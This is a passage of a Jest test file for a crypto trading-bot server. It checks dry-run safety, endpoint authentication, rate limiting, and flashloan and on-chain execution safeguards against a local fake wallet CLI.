    delete require.cache[modPath];
    process.env.ENABLE_LIVE_EXECUTION = "true";
    process.env.TRADE_ARENA_ENGINE_ADDRESS = "0x0000000000000000000000000000000000000001";
    process.env.MM_CLI_PATH = fakeMm;
    const flashSvc = require("./services/flashloanExecutionService");
    const { svc: testSvc, file } = freshService();
    try {
      flashSvc.setRiskService(testSvc);
      let threw = null;
      try {
        await flashSvc.tryExecuteArbitrage({
          chainId: 8453,
          assetIn: "0x4200000000000000000000000000000000000006",
          assetOut: "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913",
          flashAmount: "1000000",
          dexRoute: ["0x4200000000000000000000000000000000000006"],
          expectedProfitUsd: 10,
          premiumUsd: 0.09,
          estimatedGasUsd: 1.5,
          simulatedAt: Date.now(),
          simulationSource: "scanner"
        }, { auditLog: () => {} });
      } catch (err) {
        threw = err;
      }
      // The gate approved (otherwise this returns RISK_VETO, not a throw);
      // execution then fails at the fake wallet CLI.
      expect(threw).toBeDefined();
      expect(threw.code).toBe("MM_CLI_ERROR");
      // The failed submission still charged the gas budget.
      expect(testSvc.getStatus().arbDailyGasUsd).toBeCloseTo(1.5);
    } finally {
      flashSvc.setRiskService(null);
      delete process.env.ENABLE_LIVE_EXECUTION;
      delete process.env.TRADE_ARENA_ENGINE_ADDRESS;
      delete process.env.MM_CLI_PATH;
      delete require.cache[modPath];
      try { fs2.unlinkSync(fakeMm); } catch (e) { /* already gone */ }
      cleanup(file);
    }
  });
});

describe("Phase 7 — Shared fail-safe DRY_RUN helper", () => {
  const { isDryRunMode } = require("./services/dry-run");

  it("treats an unset DRY_RUN as DRY_RUN and only 'false' as LIVE", () => {
    const prev = process.env.DRY_RUN;
    try {
      delete process.env.DRY_RUN;
      expect(isDryRunMode()).toBe(true);
      process.env.DRY_RUN = "true";
      expect(isDryRunMode()).toBe(true);
      process.env.DRY_RUN = "false";
      expect(isDryRunMode()).toBe(false);
      process.env.DRY_RUN = "";
      expect(isDryRunMode()).toBe(true);
    } finally {
      if (prev === undefined) delete process.env.DRY_RUN;
      else process.env.DRY_RUN = prev;
    }
  });

  it("is the single definition used by the server and the on-chain engine", () => {
    const fs = require("fs");
    expect(fs.readFileSync("server.js", "utf8")).toContain("require('./services/dry-run')");
    expect(fs.readFileSync("services/OnchainExecutionEngine.js", "utf8")).toContain("require('./dry-run')");
    // The old `DRY_RUN === 'true'` condition must be gone from CODE (it is
    // still named in comments as history — strip those before asserting).
    const engineSrc = fs.readFileSync("services/OnchainExecutionEngine.js", "utf8")
      .replace(/\/\/.*$/gm, "")
      .replace(/\/\*[\s\S]*?\*\//g, "");
    expect(engineSrc.includes("DRY_RUN === 'true'")).toBe(false);
    expect(engineSrc).toContain("isDryRunMode() || !process.env.TRADING_PRIVATE_KEY");
  });
});

describe("Phase 8 — Endpoint auth (audit §7.2 #8)", () => {
  const app = require("./server.js");
  const db = require("./data/database.js");
  const ADDR_A = "0x8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a";
  const ADDR_B = "0x9b9b9b9b9b9b9b9b9b9b9b9b9b9b9b9b9b9b9b9b";

  const signIn = async (base, addr) => {
    const r = await fetch(base + "/api/user/login", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ address: addr })
    });
    const b = await r.json();
    expect(b.success).toBe(true);
    expect(b.session && b.session.id).toBeDefined();
    return b.session.id;
  };

  const cleanupUser = (addr) => {
    try { delete db.data.users[addr.toLowerCase()]; db.save(); } catch (e) { /* already gone */ }
  };

  it("rejects unauthenticated and wrong-address calls to /api/bot/create, /api/bot/register, /api/user/balance and /api/flash-loan/simulate", async () => {
    const srv = app.listen(0);
    await new Promise((resolve) => srv.once("listening", resolve));
    const base = "http://127.0.0.1:" + srv.address().port;
    try {
      const sessionA = await signIn(base, ADDR_A);
      const sessionB = await signIn(base, ADDR_B);
      const authA = { "Content-Type": "application/json", "x-session-id": sessionA };
      const authB = { "Content-Type": "application/json", "x-session-id": sessionB };
      const plain = { "Content-Type": "application/json" };
      const post = (p, headers, body) =>
        fetch(base + p, { method: "POST", headers, body: JSON.stringify(body) });

      const botBody = {
        name: "Phase 8 Bot",
        strategy: "Arbitrage Detection",
        riskLevel: "Moderate (5x leverage)",
        initialCapital: 100,
        userAddress: ADDR_A
      };
      const registerBody = { address: ADDR_A, bots: [{ id: "b1", auto: true, bet: 10 }] };
      const balanceBody = { address: ADDR_A, balance: 123.45 };
      const simBody = { loanAmount: 10000 };
      const cases = [
        ["/api/bot/create", botBody],
        ["/api/bot/register", registerBody],
        ["/api/user/balance", balanceBody],
        ["/api/flash-loan/simulate", simBody]
      ];
      // The address-bound endpoints (all but flash-loan/simulate, which
      // takes no address and accepts any valid session).
      const addressCases = cases.slice(0, 3);

      // No session -> 401 on all four.
      for (const [p, b] of cases) {
        const r = await post(p, plain, b);
        expect(r.status).toBe(401);
      }
      // A session for another address -> 403 on the address-bound three.
      for (const [p, b] of addressCases) {
        const r = await post(p, authB, b);
        expect(r.status).toBe(403);
      }
      // The owner's own session -> 200 on all four.
      let r = await post("/api/bot/create", authA, botBody);
      expect(r.status).toBe(200);
      expect((await r.json()).success).toBe(true);
      r = await post("/api/bot/register", authA, registerBody);
      expect(r.status).toBe(200);
      expect((await r.json()).success).toBe(true);
      r = await post("/api/user/balance", authA, balanceBody);
      const bal = await r.json();
      expect(r.status).toBe(200);
      expect(bal.success).toBe(true);
      expect(bal.user.sessionData.balance).toBe(123.45);
      r = await post("/api/flash-loan/simulate", authA, simBody);
      const sim = await r.json();
      expect(r.status).toBe(200);
      expect(sim.success).toBe(true);
      // Phase 8: the simulate response is honest — no fabricated profit.
      expect(sim.mock).toBe(true);
      expect(sim.simulated).toBe(false);
      expect(sim.opportunity.estimatedProfit).toBe(null);
      expect(sim.opportunity.loanAmount).toBe(10000);
    } finally {
      cleanupUser(ADDR_A);
      cleanupUser(ADDR_B);
      await new Promise((resolve) => srv.close(resolve));
    }
  });

  it("gates /api/safety-controls/update behind the admin token", async () => {
    const srv = app.listen(0);
    await new Promise((resolve) => srv.once("listening", resolve));
    const base = "http://127.0.0.1:" + srv.address().port;
    const saved = process.env.ADMIN_TOKEN;
    try {
      const post = (headers, body) =>
        fetch(base + "/api/safety-controls/update", {
          method: "POST",
          headers: { "Content-Type": "application/json", ...headers },
          body: JSON.stringify(body)
        });
      // Read the current limit first so the positive test below can use a
      // no-op value (requesting the same limit changes nothing).
      const statusRes = await fetch(base + "/api/safety-controls");
      const statusBody = await statusRes.json();
      const currentLimit = statusBody.safetyControls.dailyLossLimit;

      // ADMIN_TOKEN unset -> fail-closed (503), never open.
      delete process.env.ADMIN_TOKEN;
      let r = await post({}, { action: "requestLimitIncrease", newLimit: currentLimit });
      expect(r.status).toBe(503);

      // Wrong token -> 401.
      process.env.ADMIN_TOKEN = "phase8-test-admin";
      r = await post({ "x-admin-token": "wrong-token" }, { action: "requestLimitIncrease", newLimit: currentLimit });
      expect(r.status).toBe(401);

      // No token -> 401.
      r = await post({}, { action: "requestLimitIncrease", newLimit: currentLimit });
      expect(r.status).toBe(401);

      // Right token + the current limit -> 200, immediate, state unchanged.
      r = await post(
        { "x-admin-token": "phase8-test-admin" },
        { action: "requestLimitIncrease", newLimit: currentLimit }
      );
      const body = await r.json();
      expect(r.status).toBe(200);
      expect(body.success).toBe(true);
      expect(body.immediate).toBe(true);
      expect(body.limit).toBe(currentLimit);
    } finally {
      if (saved === undefined) delete process.env.ADMIN_TOKEN;
      else process.env.ADMIN_TOKEN = saved;
      await new Promise((resolve) => srv.close(resolve));
    }
  });

  it("requires a session for /api/maintenance/log and writes only with one", () => {
    const route = app.router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/maintenance/log"
    );
    expect(Boolean(route)).toBe(true);
    // Stack: [maintenanceLogLimiter, requireSession, handler].
    const guard = route.route.stack[1];
    expect(guard.name).toBe("requireSession");
    const handler = route.route.stack[2];

    const mockRes = () => {
      let statusCode = 200;
      let jsonResponse = null;
      const res = {
        status: (code) => { statusCode = code; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };
      return { res, status: () => statusCode, json: () => jsonResponse };
    };

    // No session -> 401, next() not called.
    let nextCalled = false;
    const denied = mockRes();
    guard.handle({ headers: {} }, denied.res, () => { nextCalled = true; });
    expect(denied.status()).toBe(401);
    expect(nextCalled).toBe(false);

    // A real session -> next() called.
    const session = db.createSession(ADDR_A);
    nextCalled = false;
    const allowed = mockRes();
    guard.handle(
      { headers: { "x-session-id": session.id } },
      allowed.res,
      () => { nextCalled = true; }
    );
    expect(nextCalled).toBe(true);

    // The handler itself writes the entry (fs mocked so nothing touches
    // the real maintenance log).
    const fs = require("fs");
    const origAppend = fs.appendFileSync;
    let written = null;
    fs.appendFileSync = (file, data) => { written = { file, data }; };
    try {
      const res = mockRes();
      handler.handle(
        { body: { agent: "SENTINEL", message: "phase 8 test log", level: "INFO" } },
        res.res,
        () => {}
      );
      expect(res.status()).toBe(200);
      expect(res.json().success).toBe(true);
      expect(written).toBeTruthy();
      expect(String(written.file)).toContain("sentinel.md");
      expect(String(written.data)).toContain("phase 8 test log");
    } finally {
      fs.appendFileSync = origAppend;
    }
  });

  it("rate-limits sign-in and serves autonomous-status limits from the risk service", async () => {
    const srv = app.listen(0);
    await new Promise((resolve) => srv.once("listening", resolve));
    const base = "http://127.0.0.1:" + srv.address().port;
    try {
      // The sign-in routes mint sessions, so they cannot require one — the
      // rate limiter is the protection. Hammer /api/user/signin with an
      // invalid body: the limiter counts the request before the handler
      // rejects it, so no sessions are created, and once the 100-per-15min
      // budget is spent the limiter answers 429.
      let lastStatus = 0;
      let saw429 = false;
      for (let i = 0; i < 120; i++) {
        const r = await fetch(base + "/api/user/signin", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({})
        });
        lastStatus = r.status;
        if (r.status === 429) saw429 = true;
      }
      expect(saw429).toBe(true);
      expect(lastStatus).toBe(429);

      // Autonomous-status limits are the risk service's one limit model,
      // not the old drifted env defaults (0.5 / 2).
      const res = await fetch(base + "/api/bot/autonomous-status");
      const body = await res.json();
      expect(body.success).toBe(true);
      const rl = app.riskService.getLimits();
      expect(body.limits.maxTradeUsd).toBe(rl.maxTradeUsd);
      expect(body.limits.maxDailyLossUsd).toBe(rl.dailyLossLimitUsd);
      expect(body.limits.maxOpenPositions).toBe(rl.maxOpenPositions);
      // The old drifted default (0.5) must be gone.
      expect(body.limits.maxTradeUsd === 0.5).toBe(false);
    } finally {
      await new Promise((resolve) => srv.close(resolve));
    }
  });
});

describe("Phase 8 — OnchainExecutionEngine hardening", () => {
  const fs = require("fs");
  const os = require("os");
  const path = require("path");
  const engine = require("./services/OnchainExecutionEngine");

  // Fake `mm` binary. Logs every invocation to FAKE_MM_LOG and answers
  // doctor / swap execute from env flags — never touches a real wallet.
  function writeFakeMm() {
    const fakeMm = path.join(os.tmpdir(), "fake-mm-p8-" + Date.now() + "-" + Math.random().toString(36).slice(2) + ".js");
    const logFile = fakeMm + ".log";
    fs.writeFileSync(fakeMm,
      "#!/usr/bin/env node\n" +
      "const fs = require('fs');\n" +
      "fs.appendFileSync(process.env.FAKE_MM_LOG, process.argv.slice(2).join(' ') + '\\n');\n" +
      "if (process.argv[2] === 'doctor') {\n" +
      "  console.log(JSON.stringify({ ok: true, data: { authenticated: process.env.FAKE_MM_AUTH === 'true', initialized: true } }));\n" +
      "} else if (process.argv[2] === 'swap') {\n" +
      "  console.log(JSON.stringify({ ok: true, data: { transaction: { hash: '0xFAKE00000000000000000000000000000000000000000000000000000000000001', blockNumber: 123, gasUsed: '21000', gasCostETH: '0.00001' }, destAssetAmountHuman: '9.9' } }));\n" +
      "} else {\n" +
      "  console.log(JSON.stringify({ ok: false, error: { message: 'unknown command' } }));\n" +
      "  process.exit(1);\n" +
      "}\n");
    fs.chmodSync(fakeMm, 0o755);
    fs.writeFileSync(logFile, "");
    return { fakeMm, logFile };
  }

  function readLog(logFile) {
    try { return fs.readFileSync(logFile, "utf8"); } catch (e) { return ""; }
  }

  function cleanupFiles(files) {
    for (const f of files) {
      try { fs.unlinkSync(f); } catch (e) { /* already gone */ }
      try { fs.unlinkSync(f + ".tmp"); } catch (e) { /* already gone */ }
    }
  }

  // Point the singleton's order store at a temp file and restore it after.
  function useTempOrders() {
    const prevFile = engine._ordersFile;
    const prevMax = engine._maxStoredOrders;
    const tmp = path.join(os.tmpdir(), "exec-orders-p8-" + Date.now() + "-" + Math.random().toString(36).slice(2) + ".json");
    engine._ordersFile = tmp;
    return { tmp, restore: () => { engine._ordersFile = prevFile; engine._maxStoredOrders = prevMax; } };
  }

  // Save/restore the singleton's runtime state so tests stay hermetic.
  function snapshotEngine() {
    return {
      initialized: engine.initialized,
      provider: engine.provider,
      signer: engine.signer,
      failures: engine._providerFailures,
      downUntil: engine._providerDownUntil,
      sleep: engine._sleep,
      once: engine._executeTradeOnce,
      quote: engine.getUniswapV3Quote,
      gas: engine.estimateGasParams,
      usd: engine.estimateUsdValue,
      price: engine.getTokenPriceUSD
    };
  }
  function restoreEngine(s) {
    engine.initialized = s.initialized;
    engine.provider = s.provider;
    engine.signer = s.signer;
    engine._providerFailures = s.failures;
    engine._providerDownUntil = s.downUntil;
    engine._sleep = s.sleep;
    engine._executeTradeOnce = s.once;
    engine.getUniswapV3Quote = s.quote;
    engine.estimateGasParams = s.gas;
    engine.estimateUsdValue = s.usd;
    engine.getTokenPriceUSD = s.price;
  }

  function snapshotEnv(keys) {
    const out = {};
    for (const k of keys) out[k] = process.env[k];
    return out;
  }
  function restoreEnv(saved) {
    for (const [k, v] of Object.entries(saved)) {
      if (v === undefined) delete process.env[k];
      else process.env[k] = v;
    }
  }

  it("never calls the wallet CLI in DRY_RUN, even when mm is authenticated", async () => {
    const { fakeMm, logFile } = writeFakeMm();
    const orders = useTempOrders();
    const eng = snapshotEngine();
    const env = snapshotEnv(["DRY_RUN", "MM_CLI_PATH", "MM_PATH", "FAKE_MM_LOG", "FAKE_MM_AUTH", "TRADING_PRIVATE_KEY"]);
    try {
      process.env.DRY_RUN = "true";
      process.env.MM_CLI_PATH = fakeMm;
      process.env.FAKE_MM_LOG = logFile;
      process.env.FAKE_MM_AUTH = "true";
      delete process.env.TRADING_PRIVATE_KEY;
      engine.initialized = true;
      engine.provider = null;
      engine.signer = null;

      const result = await engine.executeTrade({
        botId: "t1", fromToken: "USDC", toToken: "WETH", amount: 10, clientOrderId: "dryrun-p8-1"
      });
      expect(result.mode).toBe("DRY_RUN");
      expect(result.txHash).toBe(null);
      expect(result.pnlUsd).toBe(0);
      // The DRY_RUN return sits BEFORE the mm doctor check, so the fake
      // binary was never invoked at all — not even for `doctor`.
      expect(readLog(logFile)).toBe("");
    } finally {
      restoreEnv(env);
      restoreEngine(eng);
      orders.restore();
      cleanupFiles([fakeMm, logFile, orders.tmp]);
    }
  });

  it("honours MM_CLI_PATH for the live agent-wallet path (fake only)", async () => {
    // SAFETY: the `mm` on this machine is authenticated against Dan's real
    // server wallet, so this test must prove — before any exec — that the
    // binary the engine will invoke IS the fake. resolveMmBinary() is the
    // single place executeTrade gets its binary from (asserted from source
    // below), so if it returns the fake path, no exec can reach the real CLI.
    const { fakeMm, logFile } = writeFakeMm();
    const orders = useTempOrders();
    const eng = snapshotEngine();
    const env = snapshotEnv(["DRY_RUN", "MM_CLI_PATH", "MM_PATH", "FAKE_MM_LOG", "FAKE_MM_AUTH", "TRADING_PRIVATE_KEY"]);
    try {
      process.env.DRY_RUN = "false";
      process.env.TRADING_PRIVATE_KEY = "0x" + "11".repeat(32);
      process.env.MM_CLI_PATH = fakeMm;
      process.env.FAKE_MM_LOG = logFile;
      process.env.FAKE_MM_AUTH = "true";
      engine.initialized = true;
      engine.provider = null;
      engine.signer = null;

      const src = fs.readFileSync("services/OnchainExecutionEngine.js", "utf8");
      expect(src).toContain("const mmPath = this.resolveMmBinary();");
      expect(engine.resolveMmBinary()).toBe(fakeMm);

      const result = await engine.executeTrade({
        botId: "t1", fromToken: "USDC", toToken: "WETH", amount: 0.01, clientOrderId: "live-mm-p8-1"
      });
      expect(result.mode).toBe("AGENT_WALLET");
      expect(String(result.txHash)).toContain("0xFAKE");
      const log = readLog(logFile);
      expect(log).toContain("doctor");
      expect(log).toContain("swap execute");
    } finally {
      restoreEnv(env);
      restoreEngine(eng);
      orders.restore();
      cleanupFiles([fakeMm, logFile, orders.tmp]);
    }
  });

  it("makes order submission idempotent: a retry replays, in-flight refuses, failed retries", async () => {
    const orders = useTempOrders();
    const eng = snapshotEngine();
    const env = snapshotEnv(["DRY_RUN", "MM_CLI_PATH"]);
    try {
      process.env.DRY_RUN = "true";
      delete process.env.MM_CLI_PATH;
      engine.initialized = true;
      engine.provider = null;
      engine.signer = null;
      let calls = 0;
      const origOnce = engine._executeTradeOnce;
      engine._executeTradeOnce = async (req) => { calls++; return origOnce.call(engine, req); };

      const req = { botId: "t1", fromToken: "USDC", toToken: "WETH", amount: 5, clientOrderId: "idem-p8-1" };
      const first = await engine.executeTrade(req);
      expect(first.success).toBe(true);
      expect(first.mode).toBe("DRY_RUN");
      expect(calls).toBe(1);

      const second = await engine.executeTrade(req);
      expect(second.duplicate).toBe(true);
      expect(second.mode).toBe("DRY_RUN");
      expect(second.toAmount).toBe(5);
      expect(calls).toBe(1);

      // In-flight: refused, no execution.
      engine._recordOrder("idem-p8-submitted", { status: "submitted", createdAt: Date.now(), request: {} });
      const inflight = await engine.executeTrade({ ...req, clientOrderId: "idem-p8-submitted" });
      expect(inflight.duplicate).toBe(true);
      expect(inflight.status).toBe("submitted");
      expect(inflight.success).toBe(false);
      expect(calls).toBe(1);

      // Failed: a retry is allowed and executes.
      engine._recordOrder("idem-p8-failed", { status: "failed", createdAt: Date.now(), request: {}, error: "boom" });
      const retried = await engine.executeTrade({ ...req, clientOrderId: "idem-p8-failed" });
      expect(retried.success).toBe(true);
      expect(calls).toBe(2);
    } finally {
      restoreEnv(env);
      restoreEngine(eng);
      orders.restore();
      cleanupFiles([orders.tmp]);
    }
  });

  it("splits TWAP evenly and VWAP by profile, sums to the total, and replays a completed schedule", async () => {
    const orders = useTempOrders();
    const eng = snapshotEngine();
    const env = snapshotEnv(["DRY_RUN", "MM_CLI_PATH"]);
    try {
      process.env.DRY_RUN = "true";
      delete process.env.MM_CLI_PATH;
      engine.initialized = true;
      engine.provider = null;
      engine.signer = null;
      let calls = 0;
      let sleeps = 0;
      const origOnce = engine._executeTradeOnce;
      engine._executeTradeOnce = async (req) => { calls++; return origOnce.call(engine, req); };
      engine._sleep = async () => { sleeps++; };

      const twap = await engine.executeTwap({
        fromToken: "USDC", toToken: "WETH", totalAmount: 90, slices: 3,
        intervalMs: 100, clientOrderId: "twap-p8-1", botId: "t1"
      });
      expect(twap.status).toBe("confirmed");
      expect(twap.slices.length).toBe(3);
      expect(twap.slices.map((s) => s.amount)).toEqual([30, 30, 30]);
      expect(twap.totalFilled).toBe(90);
      expect(sleeps).toBe(2); // between slices, not before the first
      expect(calls).toBe(3);

      const vwap = await engine.executeVwap({
        fromToken: "USDC", toToken: "WETH", totalAmount: 80, slices: 3,
        volumeProfile: [1, 2, 1], intervalMs: 0, clientOrderId: "vwap-p8-1", botId: "t1"
      });
      expect(vwap.status).toBe("confirmed");
      expect(vwap.slices.map((s) => s.amount)).toEqual([20, 40, 20]);
      expect(vwap.totalFilled).toBe(80);
      expect(calls).toBe(6);

      // Re-running a completed schedule replays it without re-executing.
      const replay = await engine.executeTwap({
        fromToken: "USDC", toToken: "WETH", totalAmount: 90, slices: 3,
        intervalMs: 100, clientOrderId: "twap-p8-1", botId: "t1"
      });
      expect(replay.duplicate).toBe(true);
      expect(replay.status).toBe("confirmed");
      expect(calls).toBe(6);

      // Validation.
      let threw = null;
      try {
        await engine.executeVwap({ fromToken: "USDC", toToken: "WETH", totalAmount: 80, slices: 3, volumeProfile: [1, 2], clientOrderId: "vwap-bad" });
      } catch (e) { threw = e; }
      expect(threw).toBeDefined();
      expect(threw.message).toContain("volumeProfile");
      threw = null;
      try {
        await engine.executeTwap({ fromToken: "USDC", toToken: "WETH", totalAmount: 90, slices: 0, clientOrderId: "twap-bad" });
      } catch (e) { threw = e; }
      expect(threw).toBeDefined();
      expect(threw.message).toContain("slices");
    } finally {
      restoreEnv(env);
      restoreEngine(eng);
      orders.restore();
      cleanupFiles([orders.tmp]);
    }
  });

  it("estimates execution cost without broadcasting", async () => {
    const eng = snapshotEngine();
    try {
      engine.getUniswapV3Quote = async () => 50000000000000000n; // 0.05 WETH out
      engine.estimateUsdValue = async () => 150; // 0.05 WETH at $3,000
      engine.estimateGasParams = async () => ({
        gasLimit: 200000n,
        maxFeePerGas: 20000000000n, // 20 gwei
        maxPriorityFeePerGas: 1000000000n,
        gasPrice: 20000000000n
      });
      engine.getTokenPriceUSD = async (sym) => (sym === "ETH" ? 3000 : null);

      const cost = await engine.estimateExecutionCost({
        fromToken: "USDC", toToken: "WETH", amount: 100, slippageBps: 100
      });
      // gas: 200,000 * 20 gwei = 0.004 ETH * $3,000 = $12. Slippage: 1% of $150 = $1.50.
      expect(cost.quoteOutUsd).toBe(150);
      expect(cost.gasUsd).toBe(12);
      expect(cost.slippageUsd).toBe(1.5);
      expect(cost.totalCostUsd).toBe(13.5);
      expect(cost.netOutUsd).toBe(136.5);
    } finally {
      restoreEngine(eng);
    }
  });

  it("trips the provider-outage guard after consecutive failures and refuses to trade", async () => {
    const { fakeMm, logFile } = writeFakeMm();
    const orders = useTempOrders();
    const eng = snapshotEngine();
    const env = snapshotEnv(["DRY_RUN", "MM_CLI_PATH", "FAKE_MM_LOG", "FAKE_MM_AUTH", "TRADING_PRIVATE_KEY"]);
    try {
      // Unit: three consecutive failures trip the cooldown; success clears it.
      engine.recordProviderFailure();
      engine.recordProviderFailure();
      expect(engine.isProviderOutage()).toBe(false);
      engine.recordProviderFailure();
      expect(engine.isProviderOutage()).toBe(true);
      engine.recordProviderSuccess();
      expect(engine.isProviderOutage()).toBe(false);

      // Integration: mm not authenticated (so the mm path is skipped), the
      // RPC is down, DRY_RUN is off — the signer path must refuse with the
      // outage error and never reach a swap.
      process.env.DRY_RUN = "false";
      process.env.TRADING_PRIVATE_KEY = "0x" + "22".repeat(32);
      process.env.MM_CLI_PATH = fakeMm;
      process.env.FAKE_MM_LOG = logFile;
      process.env.FAKE_MM_AUTH = "false";
      engine.initialized = true;
      engine.signer = { address: "0x0000000000000000000000000000000000000001" };
      const downProvider = {
        getBlockNumber: async () => { throw new Error("fake rpc down"); },
        getTransactionReceipt: async () => null,
        call: async () => { throw new Error("fake provider: no contract"); }
      };
      engine.provider = downProvider;

      let threw = null;
      try {
        await engine.executeTrade({ botId: "t1", fromToken: "USDC", toToken: "WETH", amount: 0.01, clientOrderId: "outage-p8-1" });
      } catch (e) { threw = e; }
      expect(threw).toBeDefined();
      expect(threw.message).toContain("EXECUTION_PROVIDER_OUTAGE");
      expect(readLog(logFile).includes("swap execute")).toBe(false);

      // Recovery: the cooldown has expired and the RPC answers again — the
      // probe passes and the failure moves past the outage (it now fails at
      // the contract call, which is a different, non-outage error).
      engine._providerDownUntil = Date.now() - 1000;
      engine._providerFailures = 0;
      engine.provider = {
        ...downProvider,
        getBlockNumber: async () => 12345
      };
      threw = null;
      try {
        await engine.executeTrade({ botId: "t1", fromToken: "USDC", toToken: "WETH", amount: 0.01, clientOrderId: "outage-p8-2" });
      } catch (e) { threw = e; }
      expect(threw).toBeDefined();
      expect(threw.message.includes("EXECUTION_PROVIDER_OUTAGE")).toBe(false);
    } finally {
      restoreEnv(env);
      restoreEngine(eng);
      orders.restore();
      cleanupFiles([fakeMm, logFile, orders.tmp]);
    }
  });

  it("reconciles orders against receipts and prunes the store", async () => {
    const orders = useTempOrders();
    const eng = snapshotEngine();
    const env = snapshotEnv(["DRY_RUN", "MM_CLI_PATH"]);
    try {
      process.env.DRY_RUN = "true";
      delete process.env.MM_CLI_PATH;
      engine.initialized = true;
      engine.provider = null;
      engine.signer = null;

      // A DRY_RUN order has no tx hash and reconciles from the record.
      await engine.executeTrade({ botId: "t1", fromToken: "USDC", toToken: "WETH", amount: 5, clientOrderId: "recon-dry" });
      const dry = await engine.reconcileOrder("recon-dry");
      expect(dry.found).toBe(true);
      expect(dry.reconciled).toBe("NO_TX");
      expect(dry.status).toBe("confirmed");

      // Orders with a tx hash are checked against the receipt.
      const receipts = {
        "0xabc123": { status: 1, gasUsed: 21000n, gasPrice: 20000000000n, blockNumber: 999 },
        "0xdef456": { status: 0, gasUsed: 21000n, gasPrice: 20000000000n, blockNumber: 1000 }
      };
      engine.provider = {
        getTransactionReceipt: async (hash) => receipts[hash] || null,
        getBlockNumber: async () => 1001
      };
      engine._recordOrder("recon-tx", { status: "submitted", createdAt: Date.now(), request: {}, result: { txHash: "0xabc123", success: true } });
      const confirmed = await engine.reconcileOrder("recon-tx");
      expect(confirmed.status).toBe("confirmed");
      expect(confirmed.reconciled).toBe("CONFIRMED");
      expect(confirmed.gasUsed).toBe("21000");

      engine._recordOrder("recon-revert", { status: "submitted", createdAt: Date.now(), request: {}, result: { txHash: "0xdef456", success: true } });
      const reverted = await engine.reconcileOrder("recon-revert");
      expect(reverted.status).toBe("reverted");
      expect(reverted.reconciled).toBe("REVERTED");

      engine._recordOrder("recon-pending", { status: "submitted", createdAt: Date.now(), request: {}, result: { txHash: "0xpending", success: true } });
      const pending = await engine.reconcileOrder("recon-pending");
      expect(pending.status).toBe("pending");
      expect(pending.reconciled).toBe("PENDING");

      const missing = await engine.reconcileOrder("no-such-order");
      expect(missing.found).toBe(false);

      // The store caps itself: with a cap of 3, recording 5 leaves 3.
      engine._maxStoredOrders = 3;
      for (let i = 0; i < 5; i++) {
        engine._recordOrder("prune-" + i, { status: "confirmed", createdAt: Date.now() + i, request: {}, result: {} });
      }
      const store = engine._loadOrders();
      expect(Object.keys(store.orders).length).toBe(3);
    } finally {
      restoreEnv(env);
      restoreEngine(eng);
      orders.restore();
      cleanupFiles([orders.tmp]);
    }
  });
});

describe("Phase 8 — Flashloan leftovers", () => {
  const fs = require("fs");
  const os = require("os");
  const path = require("path");
  const RiskManagementService = require("./services/RiskManagementService");

  function freshService() {
    const file = path.join(os.tmpdir(), "risk-p8-" + Date.now() + "-" + Math.random().toString(36).slice(2) + ".json");
    const svc = new RiskManagementService({ stateFile: file });
    return { svc, file };
  }
  function cleanup(file) {
    for (const f of [file, file + ".tmp"]) {
      try { fs.unlinkSync(f); } catch (e) { /* already gone */ }
    }
  }

  function writeFakeMm(script) {
    const fakeMm = path.join(os.tmpdir(), "fake-mm-p8-" + Date.now() + "-" + Math.random().toString(36).slice(2) + ".js");
    fs.writeFileSync(fakeMm, "#!/usr/bin/env node\n" + script);
    fs.chmodSync(fakeMm, 0o755);
    return fakeMm;
  }

  function goodArb() {
    return {
      chainId: 8453,
      assetIn: "0x4200000000000000000000000000000000000006",
      assetOut: "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913",
      flashAmount: "1000000",
      dexRoute: ["0x4200000000000000000000000000000000000006"],
      expectedProfitUsd: 10,
      premiumUsd: 0.09,
      estimatedGasUsd: 1.5,
      simulatedAt: Date.now(),
      simulationSource: "scanner"
    };
  }

  // Fresh-require the flashloan service with the given env (it reads the
  // live-execution flag and the contract address at require time).
  function requireFlashSvc(env) {
    const modPath = require.resolve("./services/flashloanExecutionService");
    delete require.cache[modPath];
    for (const [k, v] of Object.entries(env)) process.env[k] = v;
    return { flashSvc: require("./services/flashloanExecutionService"), modPath };
  }
  function releaseFlashSvc(modPath, keys) {
    for (const k of keys) delete process.env[k];
    delete require.cache[modPath];
  }

  it("deducts the Aave premium in validateOpportunity and fails closed without one", () => {
    const { flashSvc, modPath } = requireFlashSvc({
      ENABLE_LIVE_EXECUTION: "true",
      TRADE_ARENA_ENGINE_ADDRESS: "0x0000000000000000000000000000000000000001"
    });
    try {
      const validate = flashSvc._validateOpportunity;
      // No premium at all -> fails closed, never treated as zero.
      let threw = null;
      try {
        validate({ expectedProfitUsd: 10, estimatedGasUsd: 1.5 });
      } catch (e) { threw = e; }
      expect(threw).toBeDefined();
      expect(threw.code).toBe("PREMIUM_NOT_SUPPLIED");

      // Premium deducted: 10 - 1.5 - 4 = 4.50 < 5 minimum -> refused.
      threw = null;
      try {
        validate({ expectedProfitUsd: 10, estimatedGasUsd: 1.5, premiumUsd: 4 });
      } catch (e) { threw = e; }
      expect(threw).toBeDefined();
      expect(threw.code).toBe("INSUFFICIENT_MARGIN");
      expect(threw.message).toContain("4.50");

      // The old formula (10 - 1.5 = 8.50) would have passed this; the
      // premium-deducted net is what must clear the bar.
      validate({ expectedProfitUsd: 10, estimatedGasUsd: 1.5, premiumUsd: 0.09 });
    } finally {
      releaseFlashSvc(modPath, ["ENABLE_LIVE_EXECUTION", "TRADE_ARENA_ENGINE_ADDRESS"]);
    }
  });

  it("quotes the flash size in ArbitrageEngine, so the premium has no 10x fudge", async () => {
    const arb = require("./services/ArbitrageEngine");
    const flashSvc = require("./services/flashloanExecutionService");
    const origRunMM = arb.runMM;
    const origTry = flashSvc.tryExecuteArbitrage;
    const savedCliPath = process.env.MM_CLI_PATH;
    const savedLive = process.env.ENABLE_LIVE_EXECUTION;
    let captured = null;
    const quoteCmds = [];
    try {
      delete process.env.ENABLE_LIVE_EXECUTION;
      arb.runMM = async (cmd) => {
        if (cmd.startsWith("price spot")) return { ok: true, data: {} };
        if (cmd.startsWith("swap quote")) {
          quoteCmds.push(cmd);
          return {
            ok: true,
            data: { quote: { priceData: { priceImpact: "0", totalToAmountUsd: "101", totalFromAmountUsd: "100" } } }
          };
        }
        return null;
      };
